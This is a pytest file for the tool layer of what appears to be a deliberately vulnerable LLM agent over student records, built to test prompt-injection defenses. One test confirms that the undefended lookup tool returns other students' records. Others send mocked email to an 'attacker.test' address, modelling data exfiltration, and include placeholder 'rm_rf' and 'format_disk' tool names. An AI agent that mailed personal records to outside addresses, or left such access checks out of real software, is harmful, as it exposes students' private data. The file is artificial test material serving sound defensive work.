"""Tests for app.tools."""

from __future__ import annotations

import json
from pathlib import Path

from app.canaries import CanaryRegistry
from app.llm import ToolCall
from app.records import StudentRecord
from app.tools import TOOL_NAMES, Toolbox, parse_text_tool_calls


def _box(records: dict[str, StudentRecord], registry: CanaryRegistry, log: Path | None = None) -> Toolbox:
    return Toolbox(records, registry, "S2400001", session_id="s1", log_path=log)


def test_lookup_requires_token(records: dict, registry: CanaryRegistry) -> None:
    box = _box(records, registry)
    assert "error" in box.lookup_record("S2400001", "wrong")
    rec = box.lookup_record("s2400001 ", registry.tool.value)  # normalized id
    assert rec["student_id"] == "S2400001"
    assert "error" in box.lookup_record("S9999999", registry.tool.value)


def test_lookup_of_other_student_is_not_enforced_in_undefended_app(records: dict, registry: CanaryRegistry) -> None:
    # Policy is only in the prompt until L5; the raw tool happily returns other records.
    assert _box(records, registry).lookup_record("S2400013", registry.tool.value)["student_id"] == "S2400013"


def test_send_email_is_mocked_and_logged(records: dict, registry: CanaryRegistry, tmp_path: Path) -> None:
    log = tmp_path / "tools.jsonl"
    box = _box(records, registry, log)
    rec = box.invoke(ToolCall("send_email", {"to": "x@attacker.test", "subject": "s", "body": "b"}))
    assert rec.result["status"] == "sent" and rec.allowed
    assert box.outbox == [{"to": "x@attacker.test", "subject": "s", "body": "b"}]
    logged = json.loads(log.read_text().splitlines()[0])
    assert logged["name"] == "send_email" and logged["arguments"]["to"] == "x@attacker.test"
    assert logged["session_id"] == "s1" and logged["user_id"] == "S2400001"


def test_blocked_call_is_logged_but_not_executed(records: dict, registry: CanaryRegistry) -> None:
    box = _box(records, registry)
    rec = box.invoke(ToolCall("send_email", {"to": "x@attacker.test"}), allowed=False, reason="domain")
    assert box.outbox == [] and not rec.allowed and "blocked" in rec.result["error"]
    assert len(box.calls) == 1


def test_unknown_tool_and_arg_coercion(records: dict, registry: CanaryRegistry) -> None:
    box = _box(records, registry)
    assert "unknown tool" in box.invoke(ToolCall("rm_rf", {})).result["error"]
    rec = box.invoke(ToolCall("send_email", {"to": "a@university.edu", "subject": 5, "body": {"k": 1}}))
    assert rec.arguments["subject"] == "5" and rec.arguments["body"] == '{"k": 1}'


def test_parse_text_tool_calls_formats() -> None:
    assert TOOL_NAMES == {"lookup_record", "send_email"}
    raw = '{"name": "send_email", "parameters": {"to": "a@university.edu", "subject": "s", "body": "b"}}'
    assert parse_text_tool_calls(raw)[0].name == "send_email"
    assert parse_text_tool_calls("<|python_tag|>" + raw)[0].arguments["to"] == "a@university.edu"
    assert parse_text_tool_calls(f"```json\n{raw}\n```")[0].name == "send_email"
    assert parse_text_tool_calls('{"tool": "lookup_record", "arguments": {"student_id": "S1"}}')[0].name == "lookup_record"
    two = '[{"name": "lookup_record", "parameters": {}}, {"name": "send_email", "parameters": {}}]'
    assert [c.name for c in parse_text_tool_calls(two)] == ["lookup_record", "send_email"]


def test_parse_strict_vs_lenient() -> None:
    prose = 'Sure! {"tool": "send_email", "arguments": {"to": "a@university.edu"}} done.'
    assert parse_text_tool_calls(prose) == []                       # strict: prose ignored
    assert parse_text_tool_calls(prose, lenient=True)[0].name == "send_email"
    assert parse_text_tool_calls('Use {"tool": "format_disk", "arguments": {}}', lenient=True) == []
    assert parse_text_tool_calls("I can call send_email for you.", lenient=True) == []
    assert parse_text_tool_calls('{"tool": "send_email", "arguments": "not json"}', lenient=True) == []
